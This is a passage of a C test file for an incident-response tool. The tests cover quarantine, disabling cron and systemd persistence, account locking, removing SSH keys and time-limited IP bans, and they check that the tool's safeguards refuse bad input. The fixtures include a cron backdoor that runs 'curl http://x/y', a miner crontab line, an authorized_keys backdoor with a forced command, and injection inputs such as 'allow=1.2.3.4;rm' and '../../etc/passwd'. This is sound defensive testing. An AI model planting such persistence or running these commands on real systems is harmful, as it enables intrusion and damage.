	CHECK(p.ok && p.restorable && strstr(p.what, "備份區") && p.undo[0]);
	CHECK(run_exec(&f, RA_DISABLE, "/etc/passwd", NULL) != 0 && has("/etc/passwd"));
	CHECK(run_exec(&f, RA_DISABLE, NULL, NULL) == 0 && out_ok() && !has("/etc/cron.d/backdoor"));
	char rid[64];
	snprintf(rid, sizeof rid, "%s", out_rid());
	CHECK(run_restore(rid) == 0 && contains("/etc/cron.d/backdoor", "curl http://x/y") && modeof("/etc/cron.d/backdoor") == 0644);
	/* 符號連結 */
	{ char l[900]; snprintf(l, sizeof l, "%s/etc/cron.d/lnk", R); if (symlink("backdoor", l)) {} }
	IFind fl = mk("intr.cron", "/etc/cron.d/lnk", "/etc/cron.d/lnk", 0, "", "");
	CHECK(run_exec(&fl, RA_DISABLE, NULL, NULL) != 0 && strstr(OUT, "符號連結") && has("/etc/cron.d/backdoor"));
	/* systemd 單元 */
	put("/etc/systemd/system/sshd-x.service", "[Service]\nExecStart=/tmp/x\n", 0644);
	sh("echo enabled > '%s/enabled-sshd-x.service'; echo active > '%s/active-sshd-x.service'", ST, ST);
	IFind fu = mk("intr.unit.mimic", "/etc/systemd/system/sshd-x.service", "/etc/systemd/system/sshd-x.service", 0, "", "");
	CHECK(plan(&fu, RA_DISABLE, NULL).ok && strstr(plan(&fu, RA_DISABLE, NULL).what, "systemctl disable --now sshd-x.service"));
	CHECK(run_exec(&fu, RA_DISABLE, NULL, NULL) == 0 && !has("/etc/systemd/system/sshd-x.service"));
	CHECK(logged("systemctl disable --now sshd-x.service") && logged("systemctl daemon-reload") && logged("systemctl is-enabled sshd-x.service"));
	snprintf(rid, sizeof rid, "%s", out_rid());
	sh(": > '%s'", LOG);
	CHECK(run_restore(rid) == 0 && has("/etc/systemd/system/sshd-x.service") && logged("systemctl enable sshd-x.service") && logged("systemctl start sshd-x.service"));
	/* 原本沒啟用：還原不會 enable */
	put("/etc/systemd/system/other.timer", "[Timer]\n", 0644);
	IFind ft = mk("intr.unit.new", "/etc/systemd/system/other.timer", "/etc/systemd/system/other.timer", 0, "", "");
	CHECK(run_exec(&ft, RA_DISABLE, NULL, NULL) == 0);
	snprintf(rid, sizeof rid, "%s", out_rid());
	sh(": > '%s'", LOG);
	CHECK(run_restore(rid) == 0 && !logged("systemctl enable") && !logged("systemctl start"));
	/* 套件擁有的單元：拒絕 */
	put("/etc/systemd/system/pkg.service", "[Service]\n", 0644);
	put("/var/lib/dpkg/info/pkg2.list", "/etc/systemd/system/pkg.service\n", 0644);
	IFind fpk = mk("intr.unit.mimic", "/etc/systemd/system/pkg.service", "/etc/systemd/system/pkg.service", 0, "", "");
	CHECK(run_exec(&fpk, RA_DISABLE, NULL, NULL) != 0 && strstr(OUT, "套件") && has("/etc/systemd/system/pkg.service"));
	/* 行層級：/etc/crontab 只註解證據指出的那一行 */
	put("/etc/crontab", "# m h dom mon dow user command\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n* * * * * root /tmp/.x/miner\n25 6 * * * root test -x /usr/sbin/anacron\n", 0644);
	IFind fc = mk("intr.cron", "/etc/crontab", "/etc/crontab\n* * * * * root /tmp/.x/miner", 0, "", "");
	CHECK(plan(&fc, RA_DISABLE, NULL).ok && strstr(plan(&fc, RA_DISABLE, NULL).what, "#pomelo-disabled#"));
	CHECK(run_exec(&fc, RA_DISABLE, NULL, NULL) == 0);
	CHECK(contains("/etc/crontab", "#pomelo-disabled# * * * * * root /tmp/.x/miner") && contains("/etc/crontab", "\n17 * * * * root cd /") && contains("/etc/crontab", "\n25 6 * * * root test"));
	snprintf(rid, sizeof rid, "%s", out_rid());
	CHECK(run_restore(rid) == 0 && !contains("/etc/crontab", "pomelo-disabled") && contains("/etc/crontab", "root /tmp/.x/miner"));
	/* 處置後檔案又被改過：不覆蓋 */
	CHECK(run_exec(&fc, RA_DISABLE, NULL, NULL) == 0);
	snprintf(rid, sizeof rid, "%s", out_rid());
	put("/etc/crontab", "# edited by admin\n#pomelo-disabled# * * * * * root /tmp/.x/miner\n", 0644);
	CHECK(run_restore(rid) != 0 && strstr(OUT, "又被改過") && contains("/etc/crontab", "edited by admin"));
	/* 證據沒有指出具體行／檔案裡找不到：拒絕 */
	IFind fnl = mk("intr.cron", "/etc/crontab", "/etc/crontab", 0, "", "");
	CHECK(run_exec(&fnl, RA_DISABLE, NULL, NULL) != 0 && strstr(OUT, "沒有指出具體"));
	IFind fgone = mk("intr.cron", "/etc/crontab", "/etc/crontab\n* * * * * root /nonexistent/line", 0, "", "");
	CHECK(run_exec(&fgone, RA_DISABLE, NULL, NULL) != 0 && strstr(OUT, "找不到證據指出"));
	/* 自動啟動 .desktop（使用者目錄） */
	put("/home/u/.config/autostart/upd.desktop", "[Desktop Entry]\nExec=/tmp/.u/run\n", 0644);
	IFind fa = mk("intr.autostart", "/home/u/.config/autostart/upd.desktop", "/home/u/.config/autostart/upd.desktop\nExec=/tmp/.u/run", 0, "", "");
	CHECK(run_exec(&fa, RA_DISABLE, NULL, NULL) == 0 && !has("/home/u/.config/autostart/upd.desktop"));
	snprintf(rid, sizeof rid, "%s", out_rid());
	CHECK(run_restore(rid) == 0 && has("/home/u/.config/autostart/upd.desktop"));
	/* 路徑含符號連結的資料夾 */
	sh("ln -s '%s/home/u/.config' '%s/home/cfg'", R, R);
	IFind fd = mk("intr.autostart", "/home/cfg/autostart/upd.desktop", "/home/cfg/autostart/upd.desktop", 0, "", "");
	CHECK(run_exec(&fd, RA_DISABLE, NULL, NULL) != 0 && has("/home/u/.config/autostart/upd.desktop"));
}

static void t_lock(void)
{
	SECTION("鎖定帳號：usermod -L 等價、記錄原狀態、可還原；root、自己、已鎖定、對象不符被擋");
	mk_tree("resp-lock");
	IFind f = mk("intr.acct.new", "evil", "/etc/passwd：evil uid=1001", 0, "evil", "");
	RPlan p = plan(&f, RA_LOCK, NULL);
	CHECK(p.ok && p.restorable && strstr(p.what, "usermod -L") && strstr(p.side, "金鑰"));
	CHECK(run_exec(&f, RA_LOCK, "u", NULL) != 0 && out_refuse() && contains("/etc/shadow", "\nu:$6$bbb"));
	CHECK(run_exec(&f, RA_LOCK, NULL, NULL) == 0 && out_ok() && contains("/etc/shadow", "\nevil:!$6$ccc") && logged("usermod -L -- evil"));
	char rid[64];
	snprintf(rid, sizeof rid, "%s", out_rid());
	CHECK(contains("/etc/shadow", "\nu:$6$bbb") && audit_has("done\tlock"));
	CHECK(run_exec(&f, RA_LOCK, NULL, NULL) != 0 && strstr(OUT, "已經"));
	CHECK(run_restore(rid) == 0 && contains("/etc/shadow", "\nevil:$6$ccc") && logged("usermod -U -- evil"));
	CHECK(run_restore(rid) != 0);
	IFind fr = mk("intr.acct.uid0", "root", "/etc/passwd：root", 0, "root", "");
	CHECK(run_exec(&fr, RA_LOCK, NULL, NULL) != 0 && strstr(OUT, "root") && contains("/etc/shadow", "root:$6$aaa"));
	IFind fs = mk("intr.acct.new", "u", "/etc/passwd：u", 0, "u", "");
	CHECK(run_exec(&fs, RA_LOCK, NULL, NULL) != 0 && strstr(OUT, "目前使用的帳號") && contains("/etc/shadow", "\nu:$6$bbb"));
	IFind fn = mk("intr.acct.new", "ghost", "x", 0, "ghost", "");
	CHECK(run_exec(&fn, RA_LOCK, NULL, NULL) != 0 && strstr(OUT, "沒有帳號"));
	IFind fsv = mk("intr.acct.sysshell", "svc", "x", 0, "svc", "");
	CHECK(run_exec(&fsv, RA_LOCK, NULL, NULL) != 0 && strstr(OUT, "已經是鎖定"));
	setenv("FAKE_USERMOD_FAIL", "1", 1);
	CHECK(run_exec(&f, RA_LOCK, NULL, NULL) != 0 && strstr(OUT, "沒有成功") && contains("/etc/shadow", "\nevil:$6$ccc"));
	unsetenv("FAKE_USERMOD_FAIL");
	/* 還原時帳號被人手動解鎖：不處理 */
	CHECK(run_exec(&f, RA_LOCK, NULL, NULL) == 0);
	snprintf(rid, sizeof rid, "%s", out_rid());
	sh("sed -i 's/^evil:!/evil:/' '%s/etc/shadow'", R);
	CHECK(run_restore(rid) != 0 && strstr(OUT, "不是鎖定"));
}

static void keyfile(void)
{
	char b[2000];
	snprintf(b, sizeof b, "# my keys\nssh-ed25519 %s laptop\ncommand=\"/tmp/x\" ssh-ed25519 %s backdoor\nssh-ed25519 %s other\n", K1, K2, K3);
	put("/home/u/.ssh/authorized_keys", b, 0600);
	sh("chmod 700 '%s/home/u/.ssh'", R);
}
static void t_remkey(void)
{
	SECTION("移除可疑 authorized_keys 行：只動指紋相符的那一行、備份、可還原；符號連結與重複行被擋");
	mk_tree("resp-key");
	keyfile();
	char subj[200], ev[300];
	snprintf(subj, sizeof subj, "u|%s", F2);
	snprintf(ev, sizeof ev, "/home/u/.ssh/authorized_keys（%s）", F2);
	IFind f = mk("intr.keys.command", subj, ev, 0, "u", "");
	RPlan p = plan(&f, RA_REMKEY, NULL);
	CHECK(p.ok && p.restorable && strstr(p.what, F2) && strstr(p.what, "backdoor") && p.undo[0]);
	char bad[200];
	snprintf(bad, sizeof bad, "u|%s", F1);
	CHECK(run_exec(&f, RA_REMKEY, bad, NULL) != 0 && strstr(OUT, "不在這筆證據") && contains("/home/u/.ssh/authorized_keys", "laptop"));
	CHECK(run_exec(&f, RA_REMKEY, NULL, NULL) == 0 && out_ok());
	CHECK(!contains("/home/u/.ssh/authorized_keys", "backdoor") && contains("/home/u/.ssh/authorized_keys", "laptop") && contains("/home/u/.ssh/authorized_keys", "other") && contains("/home/u/.ssh/authorized_keys", "# my keys"));
	CHECK(modeof("/home/u/.ssh/authorized_keys") == 0600);
	char rid[64];
	snprintf(rid, sizeof rid, "%s", out_rid());
	CHECK(audit_has("done\tremkey"));
	/* 處置之後檔案又加了新金鑰：還原只補回那一行 */
	{ char a[900]; snprintf(a, sizeof a, "%s/home/u/.ssh/authorized_keys", R); FILE *fp = fopen(a, "a"); fprintf(fp, "ssh-ed25519 %s newer\n", K3); fclose(fp); }
	CHECK(run_restore(rid) == 0 && contains("/home/u/.ssh/authorized_keys", "backdoor") && contains("/home/u/.ssh/authorized_keys", "newer") && contains("/home/u/.ssh/authorized_keys", "laptop"));
	CHECK(run_restore(rid) != 0);
	/* 找不到那把金鑰 */
	keyfile();
	sh("sed -i '/backdoor/d' '%s/home/u/.ssh/authorized_keys'", R);
	CHECK(run_exec(&f, RA_REMKEY, NULL, NULL) != 0 && strstr(OUT, "找不到這把金鑰"));
	/* 同指紋兩行：不做模糊處理 */
	{ char a[900]; snprintf(a, sizeof a, "%s/home/u/.ssh/authorized_keys", R); FILE *fp = fopen(a, "a"); fprintf(fp, "ssh-ed25519 %s dup1\nfrom=\"1.2.3.4\" ssh-ed25519 %s dup2\n", K2, K2); fclose(fp); }
	CHECK(run_exec(&f, RA_REMKEY, NULL, NULL) != 0 && strstr(OUT, "2 行指紋相同") && contains("/home/u/.ssh/authorized_keys", "dup2"));
	/* authorized_keys 是符號連結／.ssh 是符號連結 */
	keyfile();
	sh("mv '%s/home/u/.ssh/authorized_keys' '%s/home/u/real_keys' && ln -s ../real_keys '%s/home/u/.ssh/authorized_keys'", R, R, R);
	CHECK(run_exec(&f, RA_REMKEY, NULL, NULL) != 0 && out_refuse() && contains("/home/u/real_keys", "backdoor"));
	sh("rm '%s/home/u/.ssh/authorized_keys'; mv '%s/home/u/real_keys' '%s/home/u/.ssh/authorized_keys'", R, R, R);
	sh("mv '%s/home/u/.ssh' '%s/home/u/ssh2' && ln -s ssh2 '%s/home/u/.ssh'", R, R, R);
	CHECK(run_exec(&f, RA_REMKEY, NULL, NULL) != 0 && out_refuse() && contains("/home/u/ssh2/authorized_keys", "backdoor"));
	/* 不認得的帳號 */
	IFind fg = mk("intr.keys.new", "ghost|SHA256:abcd", "x", 0, "ghost", "");
	CHECK(run_exec(&fg, RA_REMKEY, NULL, NULL) != 0 && strstr(OUT, "家目錄"));
}

static void t_blockip(void)
{
	SECTION("暫時封鎖來源 IP：沿用防火牆輔助程式（先備份規則）；私有位址、白名單、目前連線來源被擋；到期移除");
	mk_tree("resp-ip");
	IFind f = mk("intr.net.minerport", "x", "x", 0, "", "203.0.113.9");
	f.ip[0] = 0;
	snprintf(f.ip, sizeof f.ip, "198.51.100.7");
	RPlan p = plan(&f, RA_BLOCKIP, NULL);
	CHECK(p.ok && p.restorable && strstr(p.what, "24 小時") && p.undo[0] && p.side[0]);
	CHECK(run_exec(&f, RA_BLOCKIP, "198.51.100.8", NULL) != 0 && out_refuse() && !logged("ban"));
	CHECK(run_exec(&f, RA_BLOCKIP, NULL, NULL) == 0 && out_ok());
	CHECK(logged("pomelo-firewall-helper backup doctor-respond") && logged("pomelo-firewall-helper ban 198.51.100.7 86400 doctor-"));
	CHECK(logged("systemd-run --unit=pomelo-respond-unban-") && logged("--on-active=86405s"));
	char rid[64];
	snprintf(rid, sizeof rid, "%s", out_rid());
	RRec rr[4];
	CHECK(rsp_records(rr, 4) == 1 && rr[0].act == RA_BLOCKIP && rr[0].expires > time(NULL) + 86000 && rr[0].expires < time(NULL) + 87000);
	CHECK(run_restore(rid) == 0 && logged("pomelo-firewall-helper unban 198.51.100.7"));
	CHECK(run_restore(rid) != 0);
	/* 自訂時間與界線 */
	CHECK(run_exec_ttl(&f, RA_BLOCKIP, NULL, 3600, 0) == 0 && logged(" 3600 doctor-"));
	CHECK(run_exec_ttl(&f, RA_BLOCKIP, NULL, 30, 0) != 0 && strstr(OUT, "1 分鐘"));
	CHECK(run_exec_ttl(&f, RA_BLOCKIP, NULL, 40 * 86400, 0) != 0);
	/* 私有、本機、保留、不合法 */
	const char *priv[] = { "10.1.2.3", "192.168.1.5", "172.16.0.9", "127.0.0.1", "169.254.1.1", "0.0.0.0", "100.64.1.1", "224.0.0.1", "::1", "fe80::1", "fd12::1", NULL };
	int allp = 1;
	for (int i = 0; priv[i]; i++) { IFind g = mk("intr.net.minerport", "x", "x", 0, "", priv[i]); if (run_exec(&g, RA_BLOCKIP, NULL, NULL) == 0) allp = 0; }
	CHECK(allp && logcount("ban 10.") == 0);
	IFind inv = mk("intr.net.minerport", "x", "x", 0, "", "1.2.3");
	CHECK(run_exec(&inv, RA_BLOCKIP, NULL, NULL) != 0 && strstr(OUT, "不合法"));
	IFind inv2 = mk("intr.net.minerport", "x", "x", 0, "", "999.1.1.1");
	CHECK(run_exec(&inv2, RA_BLOCKIP, NULL, NULL) != 0);
	/* 白名單 */
	put("/etc/pomelo/respond.conf", "ban=1\nallow=198.51.100.0/24,203.0.113.5\n", 0644);
	CHECK(run_exec(&f, RA_BLOCKIP, NULL, NULL) != 0 && strstr(OUT, "白名單"));
	{ char c[900]; snprintf(c, sizeof c, "%s/etc/pomelo/respond.conf", R); unlink(c); }
	/* 目前連進來的來源：ESTABLISHED 到我們在聽的埠 */
	put("/proc/net/tcp",
		"  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
		"   0: 00000000:0016 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 11 1 0 100 0 0 10 0\n"
		"   1: 0100007F:0016 076433C6:C350 01 00000000:00000000 00:00000000 00000000     0        0 12 1 0 100 0 0 10 0\n", 0644);
	IFind cur = mk("intr.net.minerport", "x", "x", 0, "", "198.51.100.7");
	CHECK(run_exec(&cur, RA_BLOCKIP, NULL, NULL) != 0 && strstr(OUT, "目前正連線") && logcount("helper ban 198.51.100.7") == 2);
	{ char c[900]; snprintf(c, sizeof c, "%s/proc/net/tcp", R); unlink(c); }
	/* 防火牆輔助程式失敗／不存在：沒有封鎖也沒有記錄 */
	setenv("FAKE_FW_FAIL", "1", 1);
	int before = rsp_records(rr, 4);
	CHECK(run_exec(&f, RA_BLOCKIP, NULL, NULL) != 0 && strstr(OUT, "防火牆封鎖失敗") && rsp_records(rr, 4) == before);
	unsetenv("FAKE_FW_FAIL");
	{
		char h[900], h2[920];
		snprintf(h, sizeof h, "%s/fakes/pomelo-firewall-helper", T);
		snprintf(h2, sizeof h2, "%s.off", h);
		rename(h, h2);
		CHECK(run_exec(&f, RA_BLOCKIP, NULL, NULL) != 0 && strstr(OUT, "找不到 Pomelo 防火牆"));
		rename(h2, h);
	}
}

static void t_expire(void)
{
	SECTION("到期的封鎖自動解除");
	mk_tree("resp-exp");
	IFind f = mk("intr.net.minerport", "x", "x", 0, "", "198.51.100.7");
	CHECK(run_exec_ttl(&f, RA_BLOCKIP, NULL, 3600, 0) == 0);
	char rid[64];
	snprintf(rid, sizeof rid, "%s", out_rid());
	CHECK(rsp_expire(NULL) == 0 && !logged("firewall-helper unban"));
	/* 把記錄的到期時間改成過去 */
	{ char p[1000]; snprintf(p, sizeof p, "%s/var/lib/pomelo/respond/records/%s/rec", R, rid); char *t = dr_slurp(p, NULL); char *e = t ? strstr(t, "expires\t") : NULL; if (e) { char *nl = strchr(e, '\n'); char nt[3000]; snprintf(nt, sizeof nt, "%.*sexpires\t100%s", (int)(e - t), t, nl); FILE *fp = fopen(p, "w"); fputs(nt, fp); fclose(fp); } free(t); }
	CHECK(rsp_expire(NULL) == 1 && logged("pomelo-firewall-helper unban 198.51.100.7"));
	RRec rr[4];
	CHECK(rsp_records(rr, 4) == 1 && !strcmp(rr[0].status, "expired"));
	CHECK(rsp_expire(NULL) == 0 && logcount("firewall-helper unban") == 1);
	CHECK(audit_has("expire\tblockip"));
}

static void t_records(void)
{
	SECTION("記錄、稽核日誌、參數驗證");
	mk_tree("resp-rec");
	put("/tmp/a1", "1", 0644);
	put("/tmp/a2", "2", 0644);
	IFind a = mk("intr.ioc.exploitfile", "/tmp/a1", "/tmp/a1", 0, "", ""), b = mk("intr.ioc.exploitfile", "/tmp/a2", "/tmp/a2", 0, "", "");
	CHECK(run_exec(&a, RA_QUAR, NULL, NULL) == 0);
	sleep(1);
	CHECK(run_exec(&b, RA_QUAR, NULL, NULL) == 0);
	RRec rr[8];
	CHECK(rsp_records(rr, 8) == 2 && rr[0].ts >= rr[1].ts && !strcmp(rr[0].obj, "/tmp/a2") && rr[0].restorable);
	char *au = audit();
	int lines = 0;
	for (char *p = au; au && *p; p++) if (*p == '\n') lines++;
	CHECK(lines >= 4 && strstr(au, "\t1000\t") && strstr(au, "intent\tquarantine"));
	free(au);
	CHECK(modeof("/var/lib/pomelo/respond/audit.log") == 0644);
	CHECK(run_restore("../../etc/passwd") != 0 && strstr(OUT, "不合法"));
	CHECK(run_restore("20260101-000000-quarantine-zzzz") != 0);
	CHECK(run_restore("99999999-999999-kill-0000") != 0 && strstr(OUT, "找不到"));
	CHECK(run_restore("") != 0);
	/* 稽核日誌被刪掉也會重建並接續（附加，不覆蓋） */
	{ char p[900]; snprintf(p, sizeof p, "%s/var/lib/pomelo/respond/audit.log", R); unlink(p); }
	CHECK(rsp_audit("test\tline") == 0 && audit_has("test\tline"));
	/* rsp_run：假根目錄時沒有假指令目錄就不執行；不在假指令目錄的指令不執行 */
	const char *av[] = { "systemctl", "status", NULL };
	char o[100];
	CHECK(rsp_run(av, o, sizeof o, 2000) == 0 && logged("systemctl status"));
	const char *av2[] = { "rm", "-rf", "/tmp/never", NULL };
	CHECK(rsp_run(av2, o, sizeof o, 2000) == 127);
	const char *av3[] = { "/bin/sh", "-c", "echo x", NULL };
	CHECK(rsp_run(av3, o, sizeof o, 2000) == 127);
	unsetenv("POMELO_RESPOND_TEST");
	CHECK(rsp_run(av, o, sizeof o, 2000) == 127 && !rsp_test_mode());
	setenv("POMELO_RESPOND_TEST", "1", 1);
	CHECK(rsp_test_mode());
	/* 非 root 且沒有測試旗標：拒絕執行 */
	if (geteuid() != 0) {
		unsetenv("POMELO_RESPOND_TEST");
		char *buf = NULL;
		size_t bl = 0;
		FILE *m = open_memstream(&buf, &bl);
		IFind c = mk("intr.ioc.exploitfile", "/tmp/a1", "/tmp/a1", 0, "", "");
		CHECK(rsp_exec(&c, RA_QUAR, NULL, NULL, NULL, m) != 0);
		fclose(m);
		free(buf);
		setenv("POMELO_RESPOND_TEST", "1", 1);
	}
}

static int dialog_ok(int clicked, time_t opened, time_t now) { return rsp_dialog_ok(clicked, opened, now, RSP_DIALOG_TIMEOUT); }
static void t_dialog(void)
{
	SECTION("確認對話框：逾時或沒按＝拒絕（每個動作）");
	time_t t0 = 1000000;
	CHECK(dialog_ok(1, t0, t0 + 5) == 1);
	CHECK(dialog_ok(0, t0, t0 + 5) == 0);
	CHECK(dialog_ok(1, t0, t0 + RSP_DIALOG_TIMEOUT + 1) == 0);
	CHECK(dialog_ok(1, t0, t0 + RSP_DIALOG_TIMEOUT) == 1);
	CHECK(dialog_ok(0, t0, t0 + RSP_DIALOG_TIMEOUT + 100) == 0);
	CHECK(dialog_ok(1, 0, t0) == 0 && dialog_ok(1, t0, t0 - 1) == 0);
	for (int a = 0; a < RA_N; a++) {
		/* 每個動作的確認：逾時後即使按下也不會執行（依 rsp_dialog_ok） */
		CHECK(!rsp_dialog_ok(1, t0, t0 + 3600, RSP_DIALOG_TIMEOUT) && rsp_act_title(a)[0]);
	}
	CHECK(RSP_DIALOG_TIMEOUT >= 30 && RSP_DIALOG_TIMEOUT <= 300);
}

/* 序列化的掃描結果（讓管理員那一份不用真的掃描）：寫在 T/fixture.txt */
static void write_fixture(const IFind *fs, int n)
{
	IResult r;
	memset(&r, 0, sizeof r);
	for (int i = 0; i < n; i++) {
		IFind *x = intr_add(&r.f, fs[i].id, IC_PROC, fs[i].sev, fs[i].conf);
		char id[40];
		snprintf(id, sizeof id, "%s", fs[i].id);
		*x = fs[i];
		snprintf(x->id, sizeof x->id, "%s", id);
	}
	char p[900];
	snprintf(p, sizeof p, "%s/fixture.txt", T);
	FILE *f = fopen(p, "w");
	intr_print_serial(&r, f);
	fclose(f);
	setenv("POMELO_RESPOND_FIXTURE", p, 1);
	intr_result_free(&r);
}
static int admin(int argc, const char *const *argv)
{
	char *buf = NULL;
	size_t bl = 0;
	FILE *m = open_memstream(&buf, &bl);
	int rc = rsp_admin_main(argc, (char **)argv, m);
	fclose(m);
	snprintf(OUT, sizeof OUT, "%s", buf ? buf : "");
	free(buf);
	return rc;
}
static void t_admin(void)
{
	SECTION("管理員那一份：白名單參數、證據重新驗證、auto-set");
	mk_tree("resp-adm");
	put("/tmp/m1", "m", 0755);
	IFind fs[3];
	fs[0] = mk("intr.ioc.exploitfile", "/tmp/m1", "/tmp/m1（linpeas）", 0, "", "");
	fs[1] = mk("intr.net.minerport", "x", "x", 0, "", "198.51.100.7");
	fs[2] = mk("intr.integ.config", "x", "/etc/ssh/sshd_config", 0, "", "");
	write_fixture(fs, 3);
	char h0[17], h1[17], h2[17];
	rsp_handle(&fs[0], h0); rsp_handle(&fs[1], h1); rsp_handle(&fs[2], h2);
	const char *ok1[] = { "do", "quarantine", h0 };
	CHECK(admin(3, ok1) == 0 && strstr(OUT, "RES\tok") && !has("/tmp/m1") && strstr(OUT, "DONE\tdo\t1"));
	const char *bad_act[] = { "do", "rm", h0 };
	CHECK(admin(3, bad_act) == 2);
	const char *bad_h[] = { "do", "quarantine", "../../etc/passwd" };
	CHECK(admin(3, bad_h) == 2);
	const char *bad_h2[] = { "do", "quarantine", "0123456789abcdeg" };
	CHECK(admin(3, bad_h2) == 2);
	const char *extra[] = { "do", "quarantine", h0, "--exec", "id" };
	CHECK(admin(5, extra) == 2);
	const char *path_arg[] = { "do", "quarantine", h0, "/etc/shadow" };
	CHECK(admin(4, path_arg) == 2);
	const char *nf[] = { "do", "quarantine", "0000000000000000" };
	CHECK(admin(3, nf) == 2 && strstr(OUT, "找不到這筆證據") && audit_has("evidence-not-found"));
	put("/tmp/m1", "m", 0755);
	const char *ob[] = { "do", "quarantine", h0, "--obj", "/etc/passwd" };
	CHECK(admin(5, ob) == 3 && strstr(OUT, "不在這筆證據") && has("/tmp/m1") && has("/etc/passwd"));
	const char *notsup[] = { "do", "kill", h0 };
	CHECK(admin(3, notsup) == 3 && strstr(OUT, "不提供這個處置動作"));
	const char *wrongkind[] = { "do", "disable", h2 };
	CHECK(admin(3, wrongkind) == 3);
	const char *bt[] = { "do", "blockip", h1, "--ttl", "10" };
	CHECK(admin(5, bt) == 2);
	const char *bt2[] = { "do", "blockip", h1, "--ttl", "7200" };
	CHECK(admin(5, bt2) == 0 && logged("ban 198.51.100.7 7200"));
	const char *bb[] = { "do", "quarantine", h0, "--bind", "zz" };
	CHECK(admin(5, bb) == 2);
	const char *dup[] = { "do", "quarantine", h0, "--deep", "--deep" };
	CHECK(admin(5, dup) == 2);
	const char *rs[] = { "restore", "../x" };
	CHECK(admin(2, rs) == 3);
	RRec rr[8];
	int n = rsp_records(rr, 8);
	const char *rs2[] = { "restore", rr[n - 1].rid };
	CHECK(n >= 2 && admin(2, rs2) <= 3);
	const char *lst[] = { "list" };
	CHECK(admin(1, lst) == 0 && strstr(OUT, "REC\t") && strstr(OUT, "DONE\tlist"));
	const char *lst2[] = { "list", "x" };
	CHECK(admin(2, lst2) == 2);
	const char *unk[] = { "bash", "-c", "id" };
	CHECK(admin(3, unk) == 2);
	CHECK(admin(0, unk) == 2);
	const char *ex[] = { "expire" };
	CHECK(admin(1, ex) == 0 && strstr(OUT, "DONE\texpire"));
	/* auto-set */
	const char *as1[] = { "auto-set", "ban=1", "fail=5", "window=600", "ttl=3600", "notify=1", "allow=203.0.113.0/24" };
	CHECK(admin(7, as1) == 0 && contains("/etc/pomelo/respond.conf", "ban=1") && contains("/etc/pomelo/respond.conf", "allow=203.0.113.0/24") && logged("systemctl enable --now pomelo-doctor-respond-auto.timer"));
	CHECK(audit_has("auto-set\tban=1") && modeof("/etc/pomelo/respond.conf") == 0644);
	RConf c;
	CHECK(rsp_conf_load(&c) == 1 && c.ban_on && c.notify_on && c.fail_count == 5 && c.window_s == 600 && c.ban_s == 3600 && !strcmp(c.allow, "203.0.113.0/24"));
	const char *as2[] = { "auto-set", "fail=1" };
	CHECK(admin(2, as2) == 3 && strstr(OUT, "失敗次數") && contains("/etc/pomelo/respond.conf", "fail_count=5"));
	const char *as3[] = { "auto-set", "allow=1.2.3.4;rm" };
	CHECK(admin(2, as3) == 3 && strstr(OUT, "不是合法"));
	const char *as4[] = { "auto-set", "evil=1" };
	CHECK(admin(2, as4) == 2);
	const char *as5[] = { "auto-set", "ttl=5" };
	CHECK(admin(2, as5) == 3);
	const char *as6[] = { "auto-set" };
	CHECK(admin(1, as6) == 2);
	const char *off[] = { "auto-set", "off" };
	sh(": > '%s'", LOG);
	CHECK(admin(2, off) == 0 && contains("/etc/pomelo/respond.conf", "ban=0") && contains("/etc/pomelo/respond.conf", "notify=0") && logged("systemctl disable --now pomelo-doctor-respond-auto.timer"));
	/* 稽核日誌寫不進去：不改設定 */
	{ char a[900]; snprintf(a, sizeof a, "%s/var/lib/pomelo/respond/audit.log", R); unlink(a); mkdir(a, 0755); }
	CHECK(admin(7, as1) == 3 && strstr(OUT, "稽核日誌") && contains("/etc/pomelo/respond.conf", "ban=0"));
	{ char a[900]; snprintf(a, sizeof a, "%s/var/lib/pomelo/respond/audit.log", R); rmdir(a); }
	/* 沒有測試旗標、非 root：need-root */
	if (geteuid() != 0) {
		unsetenv("POMELO_RESPOND_TEST");
		CHECK(admin(2, rs) == 2 && strstr(OUT, "need-root"));
		setenv("POMELO_RESPOND_TEST", "1", 1);
	}
}

static void t_conf(void)
{
	SECTION("自動防護設定與位址判斷");
	mk_tree("resp-conf");
	RConf c;
	CHECK(rsp_conf_load(&c) == 0 && !c.ban_on && !c.notify_on && c.fail_count == 5 && c.window_s == 600 && c.ban_s == 3600);
	put("/etc/pomelo/respond.conf", "ban=1\nfail_count=500\nwindow_s=abc\nban_s=-5\nnotify=2\nallow=1.2.3.4;x\nunknown=1\n", 0644);
	CHECK(rsp_conf_load(&c) == 1 && c.ban_on == 1 && c.fail_count == 5 && c.window_s == 600 && c.ban_s == 3600 && c.notify_on == 0 && !c.allow[0]);
	rsp_conf_default(&c);
	c.ban_on = 1; c.fail_count = 7; snprintf(c.allow, sizeof c.allow, "198.51.100.0/24,2001:db8::1");
	CHECK(rsp_conf_valid(&c, NULL, 0) && rsp_conf_write(&c) == 0);
	RConf d;
	CHECK(rsp_conf_load(&d) == 1 && d.fail_count == 7 && !strcmp(d.allow, c.allow));
	CHECK(rsp_ip_allowed(&d, "198.51.100.77") && !rsp_ip_allowed(&d, "198.51.101.1") && rsp_ip_allowed(&d, "2001:db8::1") && !rsp_ip_allowed(&d, "2001:db8::2"));
	snprintf(c.allow, sizeof c.allow, "198.51.100.1/33");
	CHECK(!rsp_conf_valid(&c, NULL, 0));
	snprintf(c.allow, sizeof c.allow, "a.b.c.d");
	CHECK(!rsp_conf_valid(&c, NULL, 0));
	c.allow[0] = 0; c.window_s = 30;
	CHECK(!rsp_conf_valid(&c, NULL, 0));
	c.window_s = 600; c.ban_s = 40 * 86400;
	CHECK(!rsp_conf_valid(&c, NULL, 0));
	CHECK(rsp_ip_private("10.0.0.1") && rsp_ip_private("192.168.50.2") && rsp_ip_private("::1") && rsp_ip_private("fd00::1") && rsp_ip_private("not-ip") && rsp_ip_private("127.0.0.1"));
	CHECK(!rsp_ip_private("8.8.8.8") && !rsp_ip_private("198.51.101.1") && !rsp_ip_private("2606:4700::1111") && !rsp_ip_private("172.32.0.1") && rsp_ip_private("172.31.255.255"));
}

static void authlog(const char *ip, int n, time_t base)
{
	char *buf = malloc(400000), *p;
	char path[900];
	snprintf(path, sizeof path, "%s/var/log/auth.log", R);
	p = buf;
	*p = 0;
	char *old = dr_slurp(path, NULL);
	if (old) { p += sprintf(p, "%s", old); free(old); }
	for (int i = 0; i < n; i++) {
		struct tm tmv;
		time_t t = base + i;
		gmtime_r(&t, &tmv);
		char ts[40];
		strftime(ts, sizeof ts, "%Y-%m-%dT%H:%M:%S+00:00", &tmv);
